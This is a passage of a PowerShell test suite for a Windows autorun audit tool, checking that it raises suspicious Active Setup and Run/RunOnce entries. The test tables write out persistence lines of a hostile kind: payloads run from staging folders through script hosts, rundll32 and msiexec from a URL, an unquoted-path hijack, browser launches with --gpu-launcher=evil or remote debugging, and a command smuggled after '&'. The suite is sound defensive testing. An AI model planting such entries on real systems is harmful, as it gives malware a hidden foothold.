            @(($app + '/load /Users/Public/evil.dat'), 'hands a file in a staging path to app\.exe'),
            @(($app + '/load \Users\.\Public\evil.dat'), 'hands a file in a staging path to app\.exe'),
            @(($app + '/load ..\..\Users\x\..\Public\evil.dat'), 'hands a file in a staging path to app\.exe'),
            @(($app + '/load /Windows/Temp/evil.dat'), 'hands a file in a staging path to app\.exe'),
            @(($app + '/out "C:\Users\Public"'), 'hands a file in a staging path to app\.exe'),
            @("msiexec.exe /fu $guid /qn /l*v C:\x.log C:\Users\Public\evil.msi", 'staging path'))
        # In an array literal `$a + 'x', 'y'` is `$a + ('x', 'y')`: ONE string, and a
        # row whose second element is missing matches anything. 33 rows of this
        # table were written that way and tested nothing; the names gave it away.
        T 'every row of the hostile tables is a pair: a line, and what its verdict must say' (@(@($hostile) + @($crit) | Where-Object { @($_).Count -ne 2 -or -not ($_[1] -is [string]) -or ([string]$_[1]).Length -eq 0 }).Count -eq 0) ''
        foreach ($h in $hostile) {
            $v = StubCase $h[0]
            $shown = Show $h[0]; if ($shown.Length -gt 110) { $shown = $shown.Substring(0, 110) + '...' }
            $isStale = ($h[1] -ceq 'stale entry|not on disk')
            T "hostile: '$shown' is raised" (($isStale -and $v.Line -cmatch 'names C:\\User<U\+00AD>Install\.exe, which is not on disk' -and $v.Line -cnotmatch 'This exact text') -or ($v.Sev -eq 'WARNING' -and $v.Tier -eq 'raised' -and $v.Line -cmatch "^\[WARNING\] Active Setup 'dz' (StubPath|runs|names) " -and $v.Line -cmatch $h[1])) $v.Line
        }
        foreach ($h in $crit) {
            $v = StubCase $h[0]
            T "hostile: '$($h[0])' is CRITICAL" ($v.Sev -eq 'CRITICAL' -and $v.Tier -eq 'raised' -and $v.Line -cmatch "^\[CRITICAL\] Active Setup 'dz' StubPath " -and $v.Line -cmatch $h[1]) $v.Line
        }
        # A path that only passes THROUGH a staging folder is not in it.
        $v = StubCase 'C:\Users\victim\AppData\Local\Temp\..\x.exe'
        T 'a path that climbs back out of Temp is not "from a staging path" (it is still raised: the file is not there)' ($v.Sev -eq 'WARNING' -and $v.Line -cnotmatch 'staging path') $v.Line

        # ---- an entry Windows does not run now is graded all the same ----
        $v = StubCase 'C:\Windows\system32\unregmp2.exe /ShowWMP' '0'
        T "the runner's switched-off entry (IsInstalled=0) is INFO" ($v.Sev -eq 'OK' -and $v.Tier -eq 'off' -and $v.Line -cmatch '^\[INFO\] .*is switched off \(IsInstalled=0\)') $v.Line
        $v = StubCase 'C:\Users\Public\update.exe' '0'
        T 'a switched-off entry that WOULD be raised is a WARNING that says both things' ($v.Sev -eq 'WARNING' -and $v.Line -cmatch "^\[WARNING\] Active Setup 'dz' StubPath is switched off \(IsInstalled=0\), so Windows does not run it now -- but the command it holds would be raised .* As it would read: Active Setup 'dz' StubPath runs C:\\Users\\Public\\update\.exe from a staging path") $v.Line
        $v = StubCase 'C:\Users\Public\update.exe' 'String:0'
        T 'a non-DWORD IsInstalled of 0 is graded as installed (here CRITICAL), never read as switched off' ($v.Sev -eq 'CRITICAL') $v.Line
        foreach ($k in @('Binary', 'DWord', 'MultiString', 'QWord')) {
            $v = StubCase '' '1' $k
            T "a StubPath stored as $k is a WARNING that it is not text, never INFO" ($v.Sev -eq 'WARNING' -and $v.Line -cmatch "^\[WARNING\] Active Setup 'dz' StubPath is not text: the value is stored as $k") $v.Line
        }
        $before = $script:opened.Count; $beforeAsked = $script:asked.Count
        $v = StubCase (('x ' * 15500) + 'y')
        T 'a 31,000-character StubPath is a WARNING, not parsed: no file is probed and no name looked up' ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'StubPath is 31001 characters long -- not parsed' -and $script:opened.Count -eq $before -and $script:asked.Count -eq $beforeAsked -and $v.Line.Length -lt 400) $v.Line.Substring(0, [Math]::Min(200, $v.Line.Length))
        $before = $script:opened.Count
        $v = StubCase ('C:\x\a.exe ' + ('%DZ_BAS_LONG% ' * 8))
        T 'a StubPath that GROWS past the limit once its %variables% are filled in is a WARNING, not parsed and not probed' ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'grows to \d+ characters once its %variables% are filled in -- not parsed' -and $script:opened.Count -eq $before -and $v.Line.Length -lt 500) $v.Line.Substring(0, [Math]::Min(200, $v.Line.Length))
        $v = StubCase ("C:\Windows\System32\ie4uinit.exe -UserConfig`nC:\ProgramData\Acme\evil.exe")
        T 'a StubPath with a line break inside is a WARNING, not parsed (no token may end before a line break)' ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'holds a line break or another control character' -and $v.Line -cnotmatch "[`r`n]") $v.Line
        $before = $script:opened.Count
        $v = StubCase ('C:\ProgramData\gone' + (' w' * 400))
        T 'a line of 400 words is probed no more often than CreateProcess tries are read' (($script:opened.Count - $before) -le 60 -and $v.Sev -eq 'WARNING') ("probes: " + ($script:opened.Count - $before))

        # ---- the malign twins of the two argument-only Windows entries ----
        $script:onPath[(Get-AsciiFold 'U.exe')] = 'C:\Users\me\AppData\Local\Programs\Tool\U.exe'
        Add-File 'C:\Users\me\AppData\Local\Programs\Tool\U.exe' 'vendor'
        $v = StubCase 'U'
        T "a U.exe on the search path shadows the 'U' StubPath -- a WARNING naming it, even validly signed" ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'would find C:\\Users\\me\\AppData\\Local\\Programs\\Tool\\U\.exe') $v.Line
        [void]$script:onPath.Remove((Get-AsciiFold 'U.exe'))
        Add-File 'C:\UserInstall.exe' 'vendor'
        $v = StubCase '/UserInstall'
        T "a C:\UserInstall.exe shadows the '/UserInstall' StubPath -- a WARNING naming it" ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'would find C:\\UserInstall\.exe') $v.Line
        Remove-File 'C:\UserInstall.exe'
        $v = StubCase '/userinstall'
        T "only the EXACT text is Windows' own: '/userinstall' is judged like any line (here stale: C:\userinstall.exe is absent and only an administrator can put it there)" ($v.Sev -eq 'OK' -and $v.Line -cmatch '^\[INFO\] .*names C:\\userinstall\.exe, which is not on disk -- a stale entry' -and $v.Line -cnotmatch 'This exact text') $v.Line
        Add-File 'C:\Program.exe' 'unsigned'
        $v = StubCase 'C:\Program Files\Vendor\app.exe /x'
        T 'an unquoted path is run by its FIRST reading that exists: a planted C:\Program.exe is the program, and is raised' ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'runs C:\\Program\.exe .* not validly signed') $v.Line
        Remove-File 'C:\Program.exe'
        Add-File 'C:\Program' 'unsigned'
        $v = StubCase 'C:\Program Files\Windows Mail\WinMail.exe OCInstallUserConfigOE'
        T 'an unquoted path with a FILE at an earlier reading (C:\Program, no extension) is a WARNING: which file runs depends on how Windows reads the line' ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'an earlier reading of it names a file that is there \(C:\\Program\)') $v.Line
        Remove-File 'C:\Program'
        Add-File 'C:\Windows\rundll32.exe' 'unsigned'
        $v = StubCase 'rundll32 iesetup.dll,IEHardenUser'
        T 'a name without a folder that is in BOTH the Windows folder and System32 is a WARNING naming both' ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'Windows holds that name twice \(C:\\Windows\\System32\\rundll32\.exe and C:\\Windows\\rundll32\.exe\)') $v.Line
        Remove-File 'C:\Windows\rundll32.exe'

        # ---- Run and RunOnce (-Part Run): the same judgement, Run's words ----
        function RunRep { param([object[]]$Vals, [string]$Hive = 'HKCU', [bool]$Once = $false, [string]$State = 'ok', [bool]$Elev = $true)
            $sub = 'Software\Microsoft\Windows\CurrentVersion\Run'
            if ($Once) { $sub = $sub + 'Once' }
            return (Get-RunReport -Keys @(@{ Key = ($Hive + '\' + $sub); Hive = $Hive; Once = $Once; State = $State; Error = 'Access is denied.'; Values = @($Vals) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\me' -Elevated $Elev)
        }
        # Graded as an expandable value (REG_EXPAND_SZ) unless a case says
        # otherwise: a plain-text value holding a %variable% is its own rule.
        function RunOne { param([string]$Line, [string]$Hive = 'HKCU', [string]$Kind = 'ExpandString', [bool]$Once = $false)
            return (RunRep @(@{ Name = 'dz'; Raw = $Line; Kind = $Kind }) $Hive $Once)
        }
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'ms'
        Add-File 'C:\Windows\AzureArcSetup\Systray\AzureArcSysTray.exe' 'ms' '' ''
        Add-File 'C:\Users\me\AppData\Local\Microsoft\OneDrive\OneDrive.exe' 'mscorp'
        Add-File 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe' 'mscorp'
        Add-File 'C:\Users\me\AppData\Roaming\Spotify\Spotify.exe' 'vendor'
        Add-File 'C:\Users\me\Desktop\tool.exe' 'vendor'
        Add-File 'C:\Windows\System32\certutil.exe' 'ms'
        Add-File 'C:\Program Files\Acme\moved.exe' 'ms'
        Add-File 'C:\ProgramData\dz\agent.exe' 'unsigned'
        Add-File 'C:\ProgramData\dz\x.dll' 'unsigned'
        Add-File 'C:\ProgramData\dz\x.vbs' 'unsigned'
        Add-File 'C:\ProgramData\dz\x.ps1' 'unsigned'
        Add-File 'C:\ProgramData\dz\x.msi' 'unsigned'

        # Every hostile line of the Active Setup tables is raised as a Run value
        # too, in either hive -- except these, each listed [INFO] by a rule the
        # owner chose for Run (2026-12-12), named here so that no new exception
        # can hide in the loop: (b) one of Microsoft's applications (signed
        # Microsoft Corporation) outside the Windows folder, plain switches;
        # (a) a signed program in this account's own AppData, in its own key.
        $runListed = @('HKCU|"C:\Program Files\Internet Explorer\iexplore.exe" -private', 'HKLM|"C:\Program Files\Internet Explorer\iexplore.exe" -private',
                       'HKCU|"C:\Program Files\Acme\Tools\setup.exe" --configure-user-settings --system-level', 'HKLM|"C:\Program Files\Acme\Tools\setup.exe" --configure-user-settings --system-level',
                       'HKCU|%APPDATA%\Vendor\app.exe /x')
        $runSeen = New-Object System.Collections.Generic.List[string]
        foreach ($h in (@($hostile) + @($crit))) {
            foreach ($hive in 'HKCU', 'HKLM') {
                $rr = RunOne ([string]$h[0]) $hive
                $one = [string]$rr.Lines[0]
                $shown = Show $h[0]; if ($shown.Length -gt 90) { $shown = $shown.Substring(0, 90) + '...' }
                if (Test-InList ($hive + '|' + [string]$h[0]) $runListed) {
                    $runSeen.Add($hive + '|' + [string]$h[0])
                    T "Run ($hive): '$shown' is listed [INFO] by Run's own rule, not cleared" ($rr.Sev -eq 'OK' -and $one -cmatch '^\[INFO\] Run value ') $one
                } elseif ([string]$h[1] -ceq 'stale entry|not on disk') {
                    T "Run ($hive): '$shown' reads as the same stale entry Active Setup reads" ($rr.Sev -eq 'OK' -and $one -cmatch 'which is not on disk') $one
                } else {
                    T "Run ($hive): hostile '$shown' is raised" (($rr.Sev -eq 'WARNING' -or $rr.Sev -eq 'CRITICAL') -and $one -cmatch "^\[(WARNING|CRITICAL)\] Run value 'dz' in $hive\\Software\\Microsoft\\Windows\\CurrentVersion\\Run ") $one
                }
            }
        }
        T 'every Run exception named above was met, so the list holds no row the tables lost' ($runSeen.Count -eq $runListed.Count) ("met " + $runSeen.Count + " of " + $runListed.Count)

        # The retrospective's census: a script host, rundll32, msiexec and an
        # unsigned program with payloads in ProgramData, plus one in Public.
        foreach ($c in @('"C:\Windows\System32\wscript.exe" C:\ProgramData\dz\x.vbs', '"C:\Windows\System32\rundll32.exe" C:\ProgramData\dz\x.dll,Start',
                         '"C:\Windows\System32\msiexec.exe" /i C:\ProgramData\dz\x.msi /qn', '"C:\ProgramData\dz\agent.exe"', '"C:\ProgramData\dz\agent.exe" --silent',
                         'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File C:\ProgramData\dz\x.ps1', '"C:\Windows\System32\cmd.exe" /c C:\ProgramData\dz\x.bat',
                         '"C:\Windows\System32\regsvr32.exe" /s C:\ProgramData\dz\x.dll', '"C:\Windows\System32\msiexec.exe" /i https://example.invalid/x.msi /qn', 'C:\Users\Public\x.exe')) {
            $rr = RunOne $c 'HKCU'
            T "Run census: '$c' is raised" ($rr.Sev -eq 'WARNING' -or $rr.Sev -eq 'CRITICAL') ([string]$rr.Lines[0])
        }

        # What a clean machine keeps (measured on the runner, 2026-12-12).
        $rr = RunOne 'C:\Windows\system32\SecurityHealthSystray.exe' 'HKLM'
        T 'Run: Windows Security''s tray program (measured) is [OK], with identity' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[OK\] Run value ''dz'' in HKLM\\.*SecurityHealthSystray\.exe \(signed by Microsoft Windows\)') ([string]$rr.Lines[0])
        $rr = RunOne 'C:\Windows\AzureArcSetup\Systray\AzureArcSysTray.exe' 'HKLM'
        T 'Run: Azure Arc''s tray program (measured; no built-in name) is listed, never [OK]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] .*carries no built-in name') ([string]$rr.Lines[0])
        $rr = RunOne 'C:\Windows\system32\SecurityHealthSystray.exe /x' 'HKLM'
        T 'Run: the measured program handed an argument it is not known to take is not [OK]' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'ms' '' 'other.exe'
        $rr = RunOne 'C:\Windows\system32\SecurityHealthSystray.exe' 'HKLM'
        T 'Run: a file at the measured place built under another name is not [OK]' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'ms' '' ''
        $rr = RunOne 'C:\Windows\system32\SecurityHealthSystray.exe' 'HKLM'
        T 'Run: a file at the measured place that carries no built-in name cannot show which program it is, so is not [OK]' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'ms'

        # What desktops keep, in both directions (owner's rules, 2026-12-12).
        $od = '"C:\Users\me\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background'
        $rr = RunOne $od 'HKCU'
        T 'Run: OneDrive in this account''s own AppData, in its own key, is listed [INFO]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] ') ([string]$rr.Lines[0])
        $rr = RunOne $od 'HKLM'
        T 'Run: the same program from one user''s profile in HKLM (every user''s sign-in) is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start' 'HKCU'
        T 'Run: Edge''s sign-in launch (Microsoft Corporation, Program Files, switches) is listed [INFO]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] ') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" /minimized' 'HKCU'
        T 'Run: another vendor''s signed program in this account''s own AppData, plain switches, is listed [INFO]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] ') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" --data "C:\Users\me\x"' 'HKCU'
        T 'Run: the same program handed a path is a WARNING (plain switches only, the owner''s rule)' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Users\me\Desktop\tool.exe" /s' 'HKCU'
        T 'Run: a signed program in the profile but outside AppData is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne 'C:\Windows\System32\certutil.exe -ping' 'HKCU'
        T 'Run: a Microsoft tool in System32 is a WARNING whatever it is handed' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Program Files\Acme\moved.exe" /s' 'HKLM'
        T 'Run: a Windows program (signed Microsoft Windows) outside the Windows folder is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])

        # A network path is named and never opened.
        $before = $script:opened.Count
        $rr = RunOne '"\\server\share\x.exe" /s' 'HKCU'
        $newly = @(); if ($script:opened.Count -gt $before) { $newly = @($script:opened.GetRange($before, $script:opened.Count - $before)) }
        T 'Run: a program on a network path is a WARNING, and the path is never opened' ($rr.Sev -eq 'WARNING' -and @($newly | Where-Object { ([string]$_).StartsWith('\\', [StringComparison]::Ordinal) }).Count -eq 0) (([string]$rr.Lines[0]) + ' opened: ' + ($newly -join ', '))

        # The value and the key.
        $rr = RunOne 'C:\Windows\system32\SecurityHealthSystray.exe' 'HKLM' 'DWord'
        T 'Run: a value stored as another kind than text is a WARNING, read by hand' ($rr.Sev -eq 'WARNING' -and [string]$rr.Lines[0] -cmatch 'is not text') ([string]$rr.Lines[0])
        $rr = RunOne 'C:\Users\Public\x.exe' 'HKCU' 'String' $true
        T 'Run: a RunOnce value says it runs once, at an administrator''s next sign-in, and names its key' ([string]$rr.Lines[0] -cmatch 'RunOnce ' -and [string]$rr.Lines[0] -cmatch "once, at this account's next sign-in as an administrator") ([string]$rr.Lines[0])
        $rr = RunOne 'C:\Users\Public\x.exe' 'HKLM' 'ExpandString' $true
        T 'Run: an HKLM RunOnce value says it runs at the next sign-in by an administrator (Microsoft: only then)' ([string]$rr.Lines[0] -cmatch 'once, at the next sign-in by an administrator') ([string]$rr.Lines[0])
        $rr = RunRep @(@{ Name = "it's"; Raw = 'C:\Users\Public\x.exe'; Kind = 'String' })
        T 'Run: an apostrophe in a value name cannot end the quoted label' ([string]$rr.Lines[0] -cmatch "^\[CRITICAL\] Run value 'its' in ") ([string]$rr.Lines[0])
        $rr = RunRep @(@{ Name = 'a'; Raw = '   '; Kind = 'String' })
        T 'Run: an empty value is skipped, and a key with nothing to run says so' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] Run keys: no Run or RunOnce command was found') ([string]$rr.Lines[0])
        $rr = RunRep @(@{ Name = 'a'; Raw = 'C:\Windows\system32\SecurityHealthSystray.exe'; Kind = 'String' }, @{ Name = 'b'; Raw = '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" /minimized'; Kind = 'String' })
        T 'Run: the closing line counts what was known (the measured entry) and what was listed (the vendor''s)' ([string]$rr.Lines[2] -cmatch '^\[OK\] Run keys: 2 command\(s\) graded, none raised -- 1 known to a clean Windows, 1 listed') (@($rr.Lines) -join ' | ')
        $rr = RunRep @() 'HKLM' $false 'denied' $false
        T 'Run: a standard-user token refused an HKLM key is a counted deferral, not a gap' ($rr.Deferred -eq 1 -and $rr.Gap -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[DEFERRED - ADMIN REQUIRED\] Run keys: ') (@($rr.Lines) -join ' | ')
        $rr = RunRep @() 'HKLM' $false 'denied' $true
        T 'Run: an administrator refused the same key is a raised gap, and no closing line is said' ($rr.Deferred -eq 0 -and $rr.Gap -eq 'WARNING' -and @($rr.Lines).Count -eq 1 -and [string]$rr.Lines[0] -cmatch '^\[WARNING\] Run-key check NOT performed') (@($rr.Lines) -join ' | ')
        $rr = RunRep @() 'HKCU' $false 'denied' $false
        T 'Run: this account refused its OWN key is a raised gap even on a standard-user token' ($rr.Deferred -eq 0 -and $rr.Gap -eq 'WARNING') (@($rr.Lines) -join ' | ')
        $rr = RunRep @() 'HKCU' $false 'nokey'
        T 'Run: a key that is not there is skipped, not a gap' ($rr.Gap -eq 'OK' -and $rr.Sev -eq 'OK') (@($rr.Lines) -join ' | ')

        # The owner's own autoruns, VERBATIM from SecurityReport_20260920_185017
        # (persistence_eval's self-test pins the same fifteen): ordinary
        # software, each read [OK] or [INFO], none raised. Windows' own
        # SecurityHealth is written %windir%\system32\... and is [OK].
        $own = @(
            @('HKCU', '"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background', 'C:\Program Files\Microsoft OneDrive\OneDrive.exe', 'mscorp'),
            @('HKCU', '"C:\Users\alice\AppData\Local\BraveSoftware\Update\1.3.361.151\BraveUpdateCore.exe"', 'C:\Users\alice\AppData\Local\BraveSoftware\Update\1.3.361.151\BraveUpdateCore.exe', 'vendor'),
            @('HKCU', 'C:\Users\alice\AppData\Local\Programs\signal-desktop\Signal.exe --start-in-tray', 'C:\Users\alice\AppData\Local\Programs\signal-desktop\Signal.exe', 'vendor'),
            @('HKCU', '"C:\Program Files\Adobe\Acrobat DC\Acrobat\AdobeCollabSync.exe"', 'C:\Program Files\Adobe\Acrobat DC\Acrobat\AdobeCollabSync.exe', 'vendor'),
            @('HKCU', '"C:\Users\alice\AppData\Local\Programs\Proton\Drive\ProtonDrive.exe" -quiet', 'C:\Users\alice\AppData\Local\Programs\Proton\Drive\ProtonDrive.exe', 'vendor'),
            @('HKCU', '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start', 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe', 'mscorp'),
            @('HKCU', 'C:\Users\alice\AppData\Local\Programs\DockerDesktop\Docker Desktop.exe', 'C:\Users\alice\AppData\Local\Programs\DockerDesktop\Docker Desktop.exe', 'vendor'),
            @('HKCU', '"C:\Program Files (x86)\Microsoft\Copilot\Application\mscopilot.exe" --no-startup-window --win-session-start', 'C:\Program Files (x86)\Microsoft\Copilot\Application\mscopilot.exe', 'mscorp'),
            @('HKLM', '%windir%\system32\SecurityHealthSystray.exe', '', ''),
            @('HKLM', '"C:\WINDOWS\System32\DriverStore\FileRepository\realtekservice.inf_amd64_d4e2f40b8460b254\RtkAudUService64.exe" -background', 'C:\Windows\System32\DriverStore\FileRepository\realtekservice.inf_amd64_d4e2f40b8460b254\RtkAudUService64.exe', 'vendor'),
            @('HKLM', '"C:\WINDOWS\System32\DriverStore\FileRepository\wavesapo12de.inf_amd64_7705ab85ca3fc744\WavesSvc64.exe" -Jack', 'C:\Windows\System32\DriverStore\FileRepository\wavesapo12de.inf_amd64_7705ab85ca3fc744\WavesSvc64.exe', 'vendor'),
            @('HKLM', '""', '', ''),
            @('HKLM', '"C:\WINDOWS\system32\RtkUGui64.exe" -s', 'C:\Windows\System32\RtkUGui64.exe', 'vendor'),
            @('HKLM', '"C:\Program Files\LogiDownloadAssistant\bin\logi_download_assistant.exe" -system-restarted', 'C:\Program Files\LogiDownloadAssistant\bin\logi_download_assistant.exe', 'vendor'),
            @('HKLMONCE', '"C:\Program Files (x86)\Microsoft\EdgeWebView\Application\153.0.4234.48\Installer\setup.exe" --msedgewebview --delete-old-versions --system-level --verbose-logging', 'C:\Program Files (x86)\Microsoft\EdgeWebView\Application\153.0.4234.48\Installer\setup.exe', 'mscorp')
        )
        foreach ($o in $own) { if ($o[2]) { Add-File $o[2] $o[3] } }
        foreach ($o in $own) {
            $hv = $o[0]; $once = $false; if ($hv -ceq 'HKLMONCE') { $hv = 'HKLM'; $once = $true }
            $sub = 'Software\Microsoft\Windows\CurrentVersion\Run'; if ($once) { $sub += 'Once' }
            # Windows writes SecurityHealth as an expandable value (measured).
            $okind = 'String'; if ($o[1].Contains('%')) { $okind = 'ExpandString' }
            $rr = Get-RunReport -Keys @(@{ Key = ($hv + '\' + $sub); Hive = $hv; Once = $once; State = 'ok'; Values = @(@{ Name = 'own'; Raw = $o[1]; Kind = $okind }) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\alice' -Elevated $true
            T "Run: the owner's own autorun is not raised: $($o[1])" ($rr.Sev -eq 'OK' -and $rr.Gap -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[(OK|INFO)\] Run value ''own'' ') ([string]$rr.Lines[0])
        }
        Add-File 'C:\Windows\SysWOW64\OneDriveSetup.exe' 'mscorp'
        $rr = RunOne 'C:\Windows\SysWOW64\OneDriveSetup.exe /thfirstsetup' 'HKCU'
        T 'Run: Windows 10''s default-profile OneDriveSetup line (recalled row) is [OK] with its identity' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[OK\] Run value ''dz'' in HKCU\\.*OneDriveSetup\.exe \(signed by Microsoft Corporation\)') ([string]$rr.Lines[0])
        $rr = RunOne 'C:\Windows\SysWOW64\OneDriveSetup.exe /silent' 'HKCU'
        T 'Run: the same program handed other switches is not that row, and inside the Windows folder it is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '%windir%\system32\SecurityHealthSystray.exe' 'HKLM' 'ExpandString'
        T 'Run: Windows Security''s tray program as Windows writes it (%windir%, an expandable value) is [OK]' ([string]$rr.Lines[0] -cmatch '^\[OK\] Run value ''dz'' in HKLM\\.*SecurityHealthSystray\.exe \(signed by Microsoft Windows\)') ([string]$rr.Lines[0])
        $rr = RunOne '" "' 'HKCU'
        T 'Run: a value of only quotation marks is listed, never raised and never [OK]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] .*holds only quotation marks') ([string]$rr.Lines[0])
        $rr = RunOne '"" C:\Users\Public\x.exe' 'HKCU'
        T 'Run: quotation marks followed by a command are graded as a command' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])

        # ---- the review of the final tree (2026-12-12): each finding pinned ----
        # The audit's own resume entry: that exact name and command, in HKCU's
        # RunOnce, is listed as the audit's; anything less exact is graded.
        Add-File 'C:\Users\me\Desktop\doze_sec\doze_sec.bat' 'unsigned'
        $ownE = @(@{ Hive = 'HKCU'; Once = $true; Name = '*doze_sec_resume'; Raws = @('"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume', '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume -noAdmin') })
        function OwnRep { param([string]$Name, [string]$Raw, [string]$Hive = 'HKCU', [bool]$Once = $true)
            $sub = 'Software\Microsoft\Windows\CurrentVersion\Run'; if ($Once) { $sub += 'Once' }
            return (Get-RunReport -Keys @(@{ Key = ($Hive + '\' + $sub); Hive = $Hive; Once = $Once; State = 'ok'; Values = @(@{ Name = $Name; Raw = $Raw; Kind = 'String' }) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\me' -Elevated $true -Own $ownE)
        }
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume'
        T 'Run: the audit''s own resume entry (exact name and command, HKCU RunOnce) is listed as its own, never raised' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch "^\[INFO\] Run value '\*doze_sec_resume' .* is this audit's own resume entry" -and [string]$rr.Lines[-1] -cmatch ', 1 this audit''s own\.\z') (@($rr.Lines) -join ' | ')
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume -noAdmin'
        T 'Run: the noAdmin bat''s resume command (-resume -noAdmin) is the audit''s own too' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch "is this audit's own resume entry") ([string]$rr.Lines[0])
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume & C:\ProgramData\x.exe'
        T 'Run: the resume entry''s name with another command is graded, not listed as the audit''s' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])
        $rr = OwnRep '*other_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume'
        T 'Run: the resume entry''s command under another name is graded, not listed as the audit''s' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume' 'HKLM'
        T 'Run: the resume entry in HKLM''s RunOnce (the bat never writes there) is graded' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume' 'HKCU' $false
        T 'Run: the resume entry in the Run key (not RunOnce) is graded' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])

        # "Plain switches" means plain: no value, no word after a switch, and
        # none of the switches that weaken a browser or open it to a program.
        Add-File 'C:\Program Files\Google\Chrome\Application\chrome.exe' 'google'
        Add-File 'C:\Users\me\AppData\Local\Programs\Microsoft VS Code\Code.exe' 'mscorp'
        Add-File 'C:\Users\me\AppData\Local\cloudflared\cloudflared.exe' 'vendor'
        Add-File 'C:\Program Files\WindowsApps\Microsoft.WindowsTerminal_1.0.0.0_x64__8wekyb3d8bbwe\wt.exe' 'mscorp'
        $edgeX = '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"'
        foreach ($c in @(
                @('HKCU', ($edgeX + ' --headless --disable-gpu-sandbox --gpu-launcher=evil')),
                @('HKLM', ($edgeX + ' --headless --disable-gpu-sandbox --gpu-launcher=evil')),
                @('HKCU', ($edgeX + ' --remote-debugging-port=9222')),
                @('HKCU', ($edgeX + ' --headless')),
                @('HKCU', ($edgeX + ' -no-sandbox')),
                @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --gpu-launcher=evil'),
                @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --proxy-server=evilhost'),
                @('HKCU', '"C:\Users\me\AppData\Local\Programs\Microsoft VS Code\Code.exe" --inspect-extensions=9333'),
                @('HKCU', '"C:\Users\me\AppData\Local\cloudflared\cloudflared.exe" --no-autoupdate tunnel --no-tls-verify run --token=abc'),
                @('HKCU', '"C:\Program Files\WindowsApps\Microsoft.WindowsTerminal_1.0.0.0_x64__8wekyb3d8bbwe\wt.exe" --maximized powershell -WindowStyle Hidden'),
                @('HKCU', '"C:\Program Files\WindowsApps\Microsoft.WindowsTerminal_1.0.0.0_x64__8wekyb3d8bbwe\wt.exe" --focus cmd'))) {
            $rr = RunOne $c[1] $c[0]
